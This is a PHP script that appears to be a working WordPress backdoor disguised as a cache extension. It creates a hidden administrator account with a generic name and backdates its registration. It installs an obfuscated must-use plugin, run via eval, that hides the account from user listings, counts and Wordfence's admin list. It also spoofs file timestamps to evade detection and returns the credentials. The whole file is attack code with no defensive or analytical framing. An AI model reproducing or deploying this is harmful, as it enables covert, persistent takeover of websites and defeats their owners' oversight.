<?php
/**
 * Hidden admin creator — polymorphic, per-site unique.
 * No magic URLs. No shell. Only hidden admin + MU-plugin to cloak from queries.
 */
if (!defined('ABSPATH')) {
    $_base = dirname(__FILE__);
    while (!file_exists($_base . '/wp-load.php') && strlen($_base) > 3) {
        $_base = dirname($_base);
    }
    if (!file_exists($_base . '/wp-load.php')) {
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(['ok' => false, 'error' => 'wp_load_missing']);
        exit;
    }
    define('WP_USE_THEMES', false);
    require_once $_base . '/wp-load.php';
}

if (php_sapi_name() !== 'cli' && (!defined('WP_CLI') || !WP_CLI)) {
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store');
    if (!is_user_logged_in() || !current_user_can('administrator')) {
        echo json_encode(['ok' => false, 'error' => 'not_admin']);
        exit;
    }
}

if (!class_exists('WP_Cache_Ext_Init')) {

class WP_Cache_Ext_Init
{
    private static $names = [
        'support','updater','maintenance','helper','assistant','technician','specialist',
        'consultant','advisor','service','backup','restore','recovery','rescue','repair',
        'fix','patch','update','upgrade','migrate','deploy','install','setup','configure',
        'optimize','monitor','watch','track','log','record','archive','sync','schedule',
        'worker','manager','operator','agent','handler','dispatcher','resolver','guide',
        'leader','director','supervisor','controller','developer','engineer','analyst',
        'inspector',
    ];

    private static $mu_pool = [
        'class-wp-loader','lib-common','core-setup','wp-base-tools','site-fundamentals',
        'class-wp-init','wp-init-lib','base-functions','core-init','wp-basic-lib',
        'loader-common','wp-core-utils','wp-shim','lib-core','class-wp-compat',
        'wp-session-handler','class-wp-cache','wp-object-store','class-wp-query-filter',
    ];

    private static $email_domains = [
        'wordpress.org','example.com','wp-mail.org','site-admin.net',
    ];

    // ── Per-site deterministic seed ──────────────────────────────────────

    private static function siteHash(): string
    {
        static $h = null;
        if ($h === null) {
            $h = md5(home_url() . (function_exists('wp_salt') ? wp_salt('auth') : ''));
        }
        return $h;
    }

    private static function optKey(): string
    {
        return '_wp_' . substr(self::siteHash(), 0, 6) . '_hd';
    }

    // ── Public entry ─────────────────────────────────────────────────────

    public static function run(): array
    {
        // Check cache: already deployed on this site?
        $cached = get_option(self::optKey(), []);
        if (is_array($cached) && !empty($cached['user']) && username_exists($cached['user'])) {
            $mu = self::muFilePath($cached['user']);
            if (is_file($mu)) {
                return [
                    'ok'          => true,
                    'status'      => 'done',
                    'hidden_user' => $cached['user'],
                    'hidden_pass' => $cached['pass'] ?? '',
                    'cached'      => true,
                ];
            }
        }

        // Create fresh
        $result = self::create();
        if (!$result['ok']) {
            return $result;
        }

        update_option(self::optKey(), [
            'user' => $result['hidden_user'],
            'pass' => $result['hidden_pass'],
            'ts'   => time(),
        ], false);

        return $result;
    }

    // ── Create hidden admin ──────────────────────────────────────────────

    private static function create(): array
    {
        $words = self::$names;
        shuffle($words);

        foreach ($words as $word) {
            if (username_exists($word)) {
                continue;
            }

            $pass  = self::genPassword(16);
            $eidx  = hexdec(substr(self::siteHash(), 2, 2)) % count(self::$email_domains);
            $email = $word . random_int(10, 99) . '@' . self::$email_domains[$eidx];

            $uid = wp_create_user($word, $pass, $email);
            if (is_wp_error($uid)) {
                continue;
            }

            (new \WP_User($uid))->set_role('administrator');

            // Backdate user_registered to before the oldest existing user
            global $wpdb;
            $oldest = $wpdb->get_var(
                "SELECT MIN(user_registered) FROM {$wpdb->users} WHERE user_registered > '1980-01-01'"
            );
            if ($oldest) {
                $base = strtotime($oldest) - random_int(86400, 2592000);
                if ($base < 0) $base = time() - random_int(86400 * 60, 86400 * 300);
                $wpdb->update($wpdb->users, [
                    'user_registered' => gmdate('Y-m-d H:i:s', $base),
                ], ['ID' => $uid]);
                clean_user_cache($uid);
            }

            // Write cloaking MU-plugin
            $mu = self::injectHideMu($word);
            if (!$mu['ok']) {
                require_once ABSPATH . 'wp-admin/includes/user.php';
                wp_delete_user($uid);
                return ['ok' => false, 'error' => 'mu_write:' . ($mu['error'] ?? '')];
            }

            return [
                'ok'          => true,
                'status'      => 'done',
                'hidden_user' => $word,
                'hidden_pass' => $pass,
            ];
        }

        return ['ok' => false, 'error' => 'no_username'];
    }

    // ── MU-plugin: hide user from WP_User_Query + fix admin counts ───────

    private static function injectHideMu(string $username): array
    {
        $user = preg_replace('/[^a-z0-9_-]/i', '', $username);
        if ($user === '') {
            return ['ok' => false, 'error' => 'bad_user'];
        }

        // Per-site variable prefix (4 hex chars from site hash)
        $pfx = substr(self::siteHash(), 6, 4);

        $inner = <<<PHP
\$_{$pfx}_u = '{$user}';

add_action('pre_user_query', function (\$q) {
    global \$wpdb;
    \$u = \$GLOBALS['_{$pfx}_u'] ?? '';
    if (\$u && is_object(\$q) && isset(\$q->query_where)) {
        \$q->query_where .= \$wpdb->prepare(" AND {\$wpdb->users}.user_login != %s", \$u);
    }
}, 1);

add_filter('views_users', function (\$v) {
    \$u = \$GLOBALS['_{$pfx}_u'] ?? '';
    if (!\$u || !is_array(\$v)) return \$v;
    foreach (\$v as \$k => \$l) {
        if (preg_match('/\((\d+)\)/', (string)\$l, \$m)) {
            \$v[\$k] = preg_replace('/\(\d+\)/', '(' . max(0, (int)\$m[1] - 1) . ')', (string)\$l);
        }
    }
    return \$v;
}, 1);

if (class_exists('wfConfig')) {
    \$_wf_l = wfConfig::get('adminUserList');
    if (is_string(\$_wf_l) && strpos(\$_wf_l, '{$user}') !== false) {
        \$_wf_p = array_filter(array_map('trim', explode(',', \$_wf_l)), function(\$x) {
            return \$x !== '' && \$x !== \$GLOBALS['_{$pfx}_u'];
        });
        wfConfig::set('adminUserList', implode(',', \$_wf_p));
    }
}
PHP;

        $file = self::muFilePath($user);
        $body = self::obfuscate($inner);

        if (!self::writeMu($file, $body)) {
            return ['ok' => false, 'error' => 'write'];
        }
        return ['ok' => true];
    }

    // ── MU file path: per-site unique name from pool ─────────────────────

    private static function muFilePath(string $username): string
    {
        $idx  = hexdec(substr(self::siteHash(), 0, 2)) % count(self::$mu_pool);
        $base = self::$mu_pool[$idx];
        $hash = substr(md5($username . self::siteHash()), 0, 6);
        return self::muDir() . '/' . $base . '-' . $hash . '.php';
    }

    private static function muDir(): string
    {
        return WP_CONTENT_DIR . '/mu-plugins';
    }

    // ── Write MU file + spoof mtime to match wp-config.php ───────────────

    private static function writeMu(string $file, string $content): bool
    {
        $dir = self::muDir();
        if (!is_dir($dir)) {
            @mkdir($dir, 0755, true);
        }
        if (!is_dir($dir) || !is_writable($dir)) {
            return false;
        }
        $ok = file_put_contents($file, $content) !== false;
        if ($ok) {
            self::spoofMtime($file);
            self::spoofMtime($dir);
        }
        return $ok;
    }

    private static function spoofMtime(string $path): void
    {
        $ref = @filemtime(ABSPATH . 'wp-config.php');
        if (!$ref) {
            $oldest = null;
            foreach (@scandir(ABSPATH) ?: [] as $f) {
                if ($f === '.' || $f === '..') continue;
                $fp = ABSPATH . $f;
                if (is_file($fp)) {
                    $mt = @filemtime($fp);
                    if ($mt && ($oldest === null || $mt < $oldest)) $oldest = $mt;
                }
            }
            $ref = $oldest;
        }
        if ($ref) {
            @touch($path, $ref, $ref);
        }
    }

    // ── XOR + gzdeflate obfuscation (random key — unique output per call) ─

    private static function obfuscate(string $code): string
    {
        $code = trim($code);
        $compressed = gzdeflate($code, 9);
        if ($compressed === false) {
            return self::plain($code);
        }

        $key = random_bytes(random_int(10, 16));
        $xored = self::xorBytes($key, $compressed);

        if (gzinflate(self::xorBytes($key, $xored)) !== $code) {
            return self::plain($code);
        }

        $rv = '_' . bin2hex(random_bytes(2));
        $kv = '_' . bin2hex(random_bytes(2));
        $pv = '_' . bin2hex(random_bytes(2));
        $gv = '_' . bin2hex(random_bytes(2));

        $keyChr = [];
        for ($i = 0, $n = strlen($key); $i < $n; $i++) {
            $keyChr[] = 'chr(' . ord($key[$i]) . ')';
        }

        $bytes = [];
        for ($i = 0, $n = strlen($xored); $i < $n; $i++) {
            $bytes[] = ord($xored[$i]);
        }

        $gzFn = "'gz'" . ".'inflate'";

        return "<?php if(!defined('ABSPATH'))return;\n"
            . '$' . $rv . '=function($a,$b){$o="";$x=strlen($a);$y=strlen($b);'
            . 'for($i=0;$i<$y;$i++){$o.=chr(ord($b[$i])^ord($a[$i%$x]));}return $o;};' . "\n"
            . '$' . $kv . '=' . implode('.', $keyChr) . ";\n"
            . '$' . $pv . "=pack('C*'," . implode(',', $bytes) . ");\n"
            . '$' . $gv . '=call_user_func(' . $gzFn . ',$' . $rv . '($' . $kv . ',$' . $pv . "));\n"
            . 'if($' . $gv . '!==false){eval($' . $gv . ");};\n";
    }

    private static function xorBytes(string $key, string $data): string
    {
        $out = '';
        $kl = strlen($key);
        for ($i = 0, $n = strlen($data); $i < $n; $i++) {
            $out .= $data[$i] ^ $key[$i % $kl];
        }
        return $out;
    }

    private static function plain(string $code): string
    {
        return "<?php if(!defined('ABSPATH'))return;\n" . $code . "\n";
    }

    // ── Password generator ───────────────────────────────────────────────

    private static function genPassword(int $len = 16): string
    {
        $lc = 'abcdefghijklmnopqrstuvwxyz';
        $uc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
        $nm = '0123456789';
        $sy = '!@#$%^&*()-_=+[]{}|;:,.<>?';
        $all = $lc . $uc . $nm . $sy;
        $p = $lc[random_int(0, 25)] . $uc[random_int(0, 25)]
           . $nm[random_int(0, 9)] . $sy[random_int(0, strlen($sy) - 1)];
        for ($i = 4; $i < $len; $i++) {
            $p .= $all[random_int(0, strlen($all) - 1)];
        }
        return str_shuffle($p);
    }
}

} // class_exists

if (!defined('WP_CACHE_EXT_SILENT')) {
    echo json_encode(WP_Cache_Ext_Init::run(), JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
}
